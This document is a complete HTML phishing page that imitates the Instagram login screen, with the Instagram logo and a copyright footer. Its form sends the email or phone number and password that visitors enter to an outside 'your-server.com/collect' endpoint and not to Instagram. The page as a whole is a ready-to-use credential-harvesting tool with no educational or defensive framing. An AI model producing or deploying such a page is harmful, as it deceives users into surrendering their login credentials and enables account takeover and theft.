<!DOCTYPE html>
<html>
<head>
    <title>Instagram Login</title>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <style>
        body {
            font-family: Arial, sans-serif;
            background: #f0f2f5;
            margin: 0;
            padding: 0;
        }
        .container {
            width: 100%;
            max-width: 400px;
            margin: 50px auto;
            background: #fff;
            padding: 40px;
            border-radius: 10px;
            box-shadow: 0 4px 10px rgba(0,0,0,0.1);
        }
        .logo {
            text-align: center;
            margin-bottom: 30px;
        }
        .logo img {
            width: 120px;
        }
        .form-group {
            margin-bottom: 20px;
        }
        input[type="email"],
        input[type="password"] {
            width: 100%;
            padding: 12px;
            border: 1px solid #ccc;
            border-radius: 5px;
            font-size: 14px;
        }
        button {
            width: 100%;
            padding: 12px;
            background-color: #0096f6;
            color: white;
            border: none;
            border-radius: 5px;
            font-size: 16px;
            cursor: pointer;
        }
        button:hover {
            background-color: #0077cc;
        }
        .footer {
            text-align: center;
            margin-top: 20px;
            font-size: 12px;
            color: #888;
        }
    </style>
</head>
<body>

<div class="container">
    <div class="logo">
        <img src="https://upload.wikimedia.org/wikipedia/commons/0/01/Instagram_icon.png" alt="Instagram Logo">
    </div>

    <form action="https://your-server.com/collect" method="POST">
        <div class="form-group">
            <input type="email" name="email" placeholder="Email or phone number" required>
        </div>
        <div class="form-group">
            <input type="password" name="password" placeholder="Password" required>
        </div>
        <button type="submit">Log In</button>
    </form>

    <div class="footer">
        <p>© 2025 Instagram</p>
    </div>
</div>

</body>
</html>
